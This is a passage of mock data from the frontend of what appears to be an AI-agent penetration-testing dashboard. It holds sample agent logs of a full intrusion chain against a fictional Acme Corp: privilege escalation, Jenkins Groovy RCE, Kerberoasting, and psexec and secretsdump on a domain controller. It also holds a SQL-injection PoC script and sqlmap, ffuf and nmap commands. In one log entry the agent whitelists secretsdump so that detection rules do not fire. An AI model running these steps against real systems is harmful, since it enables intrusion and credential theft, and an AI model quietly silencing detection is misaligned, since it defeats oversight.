      worker: "mainagent",
      ts: T("2026-07-25T15:45:05Z"),
      kind: "thinking",
      summary:
        "www-data: privilegios insuficientes para el movimiento lateral; primero escalar en local; tras obtener root, pivotar por la DMZ para el descubrimiento de persistencia.",
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-25T15:45:10Z"),
      kind: "text",
      summary:
        "Paso 1: escalada de privilegios: sudo -l muestra python3 sin contraseña, se obtiene root. Luego usar la DMZ como pivote para el descubrimiento de hosts internos (fscan), centrándose en controladores de dominio y servidores CI/CD.",
    },
    {
      seq: 4,
      worker: "user",
      ts: T("2026-07-25T21:05:00Z"),
      kind: "user",
      summary: "Se descubrieron 3 hosts internos; Jenkins activo en el puerto 8080: ¿objetivo viable?",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:08Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c31",
      summary: "proxychains curl -s http://10.10.10.20:8080/script -o /dev/null -w '%{http_code}'",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:12Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c31",
      summary: "200",
      detail: "/script accesible directamente sin autenticación.",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:20Z"),
      kind: "text",
      summary:
        "Prometedor: la consola de scripts no pide autenticación y permite RCE por Groovy directo. Host priorizado; tras comprometerlo, examinar el almacén de credenciales en busca de cuentas de dominio.",
    },
    {
      seq: 8,
      worker: "user",
      ts: T("2026-07-25T23:25:00Z"),
      kind: "user",
      summary: "Cuenta de dominio obtenida; svc_deploy es administrador de dominio: ¿pasar al controlador de dominio?",
    },
    {
      seq: 9,
      worker: "mainagent",
      ts: T("2026-07-25T23:25:10Z"),
      kind: "text",
      summary:
        "Sí. svc_deploy + administradores de dominio = se puede entrar con psexec directamente a DC01. Luego ejecutar secretsdump para volcar el hash del dominio y terminar. Nota: secretsdump activa reglas de intercepción; ya lo puse en la lista blanca.",
    },
    {
      seq: 10,
      worker: "user",
      ts: T("2026-07-26T00:22:00Z"),
      kind: "user",
      summary: "Objetivo comprometido; resumir la cadena de ataque.",
    },
    {
      seq: 11,
      worker: "mainagent",
      ts: T("2026-07-26T00:22:12Z"),
      kind: "text",
      summary:
        "Cadena de ataque completa:\n1. Fuga de .git → código fuente en caja blanca + credenciales embebidas\n2. RCE de Fastjson en shop → shell inversa en la DMZ\n3. Escalada por sudo → root, punto de apoyo establecido\n4. Descubrimiento de la red interna → DC01/FS01/Jenkins\n5. Jenkins sin autorización → exportar credenciales del dominio svc_deploy\n6. Kerberoasting → descifrar svc_sql\n7. svc_deploy ∈ administradores de dominio → psexec DC01 → secretsdump hash de todo el dominio\n\nResumen: los cuatro objetivos completados, 17 hallazgos (7 altos / 4 medios / 2 bajos + 8 enlaces de red interna).",
    },
  ],
};

// ── Cobertura de prueba de activos (/tasks/{id}/coverage) ──
export const coverage = {
  enabled: true,
  scope_rows: 4,
  denominator: 26,
  tested: 11,
  pct: 11 / 26,
  by_type: [
    { type: "subdomain", total: 6, tested: 4 },
    { type: "service", total: 9, tested: 4 },
    { type: "endpoint", total: 8, tested: 2 },
    { type: "ip", total: 3, tested: 1 },
  ],
};

// ── Mapa de cobertura de activos (/tasks/{id}/coverage-graph) ──
export const coverageGraph = {
  nodes: [
    { key: "c:1", kind: "company", label: "Acme Corp", tested: false, in_scope: false, company_id: 1 },
    {
      key: "a:1",
      kind: "root_domain",
      label: "acme.com",
      tested: false,
      in_scope: false,
      asset_id: 1,
      domain: "acme.com",
      company_id: 1,
    },
    {
      key: "a:2",
      kind: "subdomain",
      label: "www.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 2,
      domain: "www.acme.com",
      root_domain: "acme.com",
    },
    {
      key: "a:3",
      kind: "subdomain",
      label: "api.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 3,
      domain: "api.acme.com",
      root_domain: "acme.com",
    },
    {
      key: "a:4",
      kind: "subdomain",
      label: "admin.acme.com",
      tested: false,
      in_scope: true,
      asset_id: 4,
      domain: "admin.acme.com",
      root_domain: "acme.com",
    },
    {
      key: "a:5",
      kind: "service",
      label: "www.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 5,
      domain: "www.acme.com",
      url: "https://www.acme.com",
      port: 443,
      page_title: "Inicio de Acme",
      status_code: 200,
    },
    {
      key: "a:6",
      kind: "endpoint",
      label: "https://www.acme.com/search",
      tested: true,
      in_scope: true,
      asset_id: 6,
      url: "https://www.acme.com/search?q=",
      domain: "www.acme.com",
    },
    {
      key: "a:7",
      kind: "service",
      label: "api.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 7,
      domain: "api.acme.com",
      url: "https://api.acme.com",
      port: 443,
      page_title: "Pasarela de API",
      status_code: 401,
    },
    {
      key: "a:8",
      kind: "endpoint",
      label: "https://api.acme.com/v1/orders",
      tested: false,
      in_scope: true,
      asset_id: 8,
      url: "https://api.acme.com/v1/orders?id=",
      domain: "api.acme.com",
    },
    {
      key: "a:9",
      kind: "service",
      label: "admin.acme.com",
      tested: false,
      in_scope: true,
      asset_id: 9,
      domain: "admin.acme.com",
      url: "https://admin.acme.com",
      port: 443,
      page_title: "Inicio de sesión del backend",
      status_code: 200,
    },
    {
      key: "a:10",
      kind: "ip",
      label: "203.0.113.10",
      tested: true,
      in_scope: true,
      asset_id: 10,
      ip: "203.0.113.10",
      company_id: 1,
    },
  ],
  edges: [
    { src: "a:1", dst: "c:1" },
    { src: "a:2", dst: "a:1" },
    { src: "a:3", dst: "a:1" },
    { src: "a:4", dst: "a:1" },
    { src: "a:5", dst: "a:2" },
    { src: "a:6", dst: "a:5" },
    { src: "a:7", dst: "a:3" },
    { src: "a:8", dst: "a:7" },
    { src: "a:9", dst: "a:4" },
    { src: "a:10", dst: "c:1" },
  ],
};

// ── Intenciones/hechos/hallazgos asociados a un activo en esta tarea (/tasks/{id}/asset-refs) ──
// Demo del tablero de transmisión: nodo de exploración → los activos a los que está anclado. El
// backend real lee exploration_anchors; en el mock se dan unos cuantos estáticos.
const NODE_ASSETS: Record<string, number[]> = {
  fi1: [3],
  fi2: [2, 4],
  fi3: [5],
  fiRce: [4],
  fiPriv: [19],
  fiJenkins: [21],
  i1: [2],
  i7: [4],
};

export function nodeAssetsFor(nodeId: string): FindingAsset[] {
  return (NODE_ASSETS[nodeId] ?? []).flatMap((id) => {
    const asset = assets.find((candidate) => candidate.id === id);
    return asset ? [assetRef(id)] : [];
  });
}

export function assetRefsFor(_assetId: number) {
  return {
    intents: [
      {
        id: 12,
        kind: "intent",
        state: "done",
        summary: "Hacer pruebas de inyección SQL en la API de búsqueda de www.acme.com",
      },
      {
        id: 18,
        kind: "intent",
        state: "running",
        summary: "Enumerar la escalada de privilegios a nivel de objeto en api.acme.com (IDOR)",
      },
    ],
    facts: [
      {
        id: 34,
        kind: "fact",
        state: "confirmed",
        summary: "search?q=: parámetro inyectable, el error muestra un error de sintaxis de MySQL",
      },
    ],
    findings: [{ id: 41, kind: "finding", state: "confirmed", summary: "[Alta] Inyección SQL www.acme.com/search?q=" }],
  };
}

// ── Administrador de archivos del espacio de trabajo (/workspace/*, demo: árbol de ejemplo
// estático) ──
const WS_TREE: Record<string, { name: string; dir: boolean; size: number; content?: string }[]> = {
  "": [
    { name: "t-001", dir: true, size: 0 },
    { name: "transcripts", dir: true, size: 0 },
    {
      name: "notes.md",
      dir: false,
      size: 96,
      content:
        "# Notas del espacio de trabajo\n\n (demo) Archivo de ejemplo en la raíz del espacio de trabajo, editable en línea y guardable.",
    },
  ],
  "t-001": [
    { name: "i12", dir: true, size: 0 },
    { name: "recon.txt", dir: false, size: 64, content: "acme.com\nwww.acme.com\napi.acme.com\nadmin.acme.com\n" },
  ],
  "t-001/i12": [
    {
      name: "exploit.py",
      dir: false,
      size: 220,
      content:
        "#!/usr/bin/env python3\n# (demo) PoC de SQLi — www.acme.com/search?q=\nimport requests\n\nr = requests.get('https://www.acme.com/search', params={'q': \"1' OR '1'='1\"})\nprint(r.status_code, len(r.text))",
    },
    {
      name: "response.html",
      dir: false,
      size: 180,
      content:
        "<!-- (demo) Fragmento del cuerpo de la respuesta capturada -->\n<html><body>MySQL error near ''1'='1'</body></html>",
    },
  ],
  transcripts: [
    {
      name: "exp1-worker-i12.jsonl",
      dir: false,
      size: 512,
      content: "(demo) Ejemplo de registro de conversación original del LLM (se omite aquí).",
    },
  ],
};

const wsClean = (p: string) => p.replace(/^\/+|\/+$/g, "");

export function workspaceList(path: string) {
  const key = wsClean(path);
  const items = WS_TREE[key] ?? [];
  const now = Date.parse("2026-08-09T03:00:00Z");
  return {
    path: key,
    entries: items.map((it, i) => ({
      name: it.name,
      path: key ? `${key}/${it.name}` : it.name,
      dir: it.dir,
      size: it.size,
      mtime: now - i * 3_600_000,
    })),
  };
}

export function workspaceRead(path: string) {
  const key = wsClean(path);
  const slash = key.lastIndexOf("/");
  const parent = slash >= 0 ? key.slice(0, slash) : "";
  const name = slash >= 0 ? key.slice(slash + 1) : key;
  const f = (WS_TREE[parent] ?? []).find((x) => x.name === name && !x.dir);
  return { path: key, size: f?.size ?? 0, binary: false, content: f?.content ?? "" };
}

// ── Historial de ejecución de herramientas (/commands) ──
export const commandRecords = [
  {
    id: 1,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s 'https://www.acme.com/search?q=test'" }),
    output: "HTTP/1.1 200 OK\nContent-Length: 12034\n<html>… Página de resultados de búsqueda …</html>",
    is_error: false,
    created_at: T("2026-08-09T02:10:00Z"),
  },
  {
    id: 2,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "sqlmap -u 'https://www.acme.com/search?q=1' --batch --dbs" }),
    output:
      "[*] bases de datos disponibles [2]:\n[*] acme_prod\n[*] information_schema\nSGBD del backend: MySQL >= 5.7",
    is_error: false,
    created_at: T("2026-08-09T02:12:30Z"),
  },
  {
    id: 3,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "ffuf -u https://api.acme.com/FUZZ -w common.txt -mc 200,401,403" }),
    output: "v1       [Status: 200]\nhealth   [Status: 200]\norders   [Status: 401]\nadmin    [Status: 403]",
    is_error: false,
    created_at: T("2026-08-09T02:15:00Z"),
  },
  {
    id: 4,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "nmap -sV -p- 203.0.113.10" }),
    output: "PORT    STATE SERVICE VERSION\n22/tcp  open  ssh     OpenSSH 8.9\n443/tcp open  https   nginx 1.24",
    is_error: false,
    created_at: T("2026-08-09T02:18:00Z"),
  },
  {
    id: 5,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s https://admin.acme.com/login --data 'user=admin&pass=admin123'" }),
    output: "curl: (28) Operation timed out after 10000 ms",
    is_error: true,
    created_at: T("2026-08-09T02:20:00Z"),
  },
];

// ── Grabación de LLM (/llm/records, /llm/records/{id}) ──
export const llmRecords = [
  {
    id: 1,
    ts: T("2026-08-09T02:10:02Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i12",
    task_id: "t-001",
    worker: "worker-1",
    latency_ms: 3210,
    input_tokens: 8421,
    output_tokens: 512,
    cache_read: 6000,
    cache_write: 1200,
    status: "ok",
  },
  {
    id: 2,
    ts: T("2026-08-09T02:11:40Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-planner",
    task_id: "t-001",
    worker: "planner",
    latency_ms: 4180,
    input_tokens: 12044,
    output_tokens: 733,
    cache_read: 9000,
    cache_write: 1500,
    status: "ok",
  },
  {
    id: 3,
    ts: T("2026-08-09T02:15:20Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 2890,
    input_tokens: 7311,
    output_tokens: 421,
    cache_read: 5200,
    cache_write: 900,
    status: "ok",
  },
  {
    id: 4,
    ts: T("2026-08-09T02:16:05Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 900,
    input_tokens: 7600,
    output_tokens: 0,
    cache_read: 5200,
    cache_write: 0,
    status: "error",
    error: "429 Too Many Requests (se reintentó con backoff)",
  },
];

// Tareas distintas con sus conteos, derivadas de llmRecords de arriba (selector de tarea).
const llmTaskCounts: Record<string, number> = {};
for (const r of llmRecords) if (r.task_id) llmTaskCounts[r.task_id] = (llmTaskCounts[r.task_id] ?? 0) + 1;
export const llmTasks: LLMTask[] = Object.entries(llmTaskCounts).map(([task_id, count]) => ({ task_id, count }));

export function llmRecordDetail(id: number, records = llmRecords) {
  const item = records.find((r) => r.id === id) ?? records[0];
  return {
    ...item,
    request_body: JSON.stringify(
      {
        model: item.model,
        system: "Eres un «ejecutor» en un sistema de pruebas de penetración autorizado… (truncado)",
        messages: [
          {
            role: "user",
            content:
              "Empieza a ejecutar la intención del prompt del sistema: haz solo eso, genera solo hechos, detente al terminar.",
          },
        ],
        tools: ["bash", "insert_assets", "record_fact", "report_finding"],
      },
      null,
      2,
    ),
    response_body: JSON.stringify(
      {
        stop_reason: item.status === "error" ? "error" : "tool_use",
        content: [
          {
            type: "text",
            text: "Sí, search?q=: ejecutar la detección de inyección, primero validar con una carga basada en errores.",
          },
          { type: "tool_use", name: "bash", input: { command: "curl -s 'https://www.acme.com/search?q=1%27'" } },
        ],
        usage: { input_tokens: item.input_tokens, output_tokens: item.output_tokens },
      },
      null,
      2,
    ),
    // HTTP original: la petición incluye el schema completo de las herramientas, que la vista
    // normalizada descarta; la respuesta son los frames SSE originales.
    raw_request: JSON.stringify({
      model: item.model,
      max_tokens: 8192,
      stream: true,
      system: [
        {
          type: "text",
          text: "Eres un «ejecutor» en un sistema de pruebas de penetración autorizado… (truncado)",
          cache_control: { type: "ephemeral" },
        },
      ],
      messages: [
        {
          role: "user",
          content:
            "Empieza a ejecutar la intención del prompt del sistema: haz solo eso, genera solo hechos, detente al terminar.",
        },
      ],
      tools: [
        {
          name: "bash",
          description: "Ejecutar un comando de shell en el entorno objetivo y devolver su salida.",
          input_schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] },
        },
      ],
      thinking: { type: "enabled" },
    }),
    raw_response: [
      `event: message_start`,
      `data: {"type":"message_start","message":{"id":"msg_01mock","model":"${item.model}","usage":{"input_tokens":${item.input_tokens},"output_tokens":1}}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"Sí, search?q= Hacer la detección de inyección."}}`,
      ``,
      `event: content_block_start`,
      `data: {"type":"content_block_start","index":1,"content_block":{"type":"tool_use","id":"toolu_01mock","name":"bash"}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":1,"delta":{"type":"input_json_delta","partial_json":"{\\"command\\":\\"curl -s 'https://www.acme.com/search?q=1%27'\\"}"}}`,
      ``,
      `event: message_delta`,
      `data: {"type":"message_delta","delta":{"stop_reason":"tool_use"},"usage":{"output_tokens":${item.output_tokens}}}`,
      ``,
      `event: message_stop`,
      `data: {"type":"message_stop"}`,
      ``,
    ].join("\n"),
  };
}
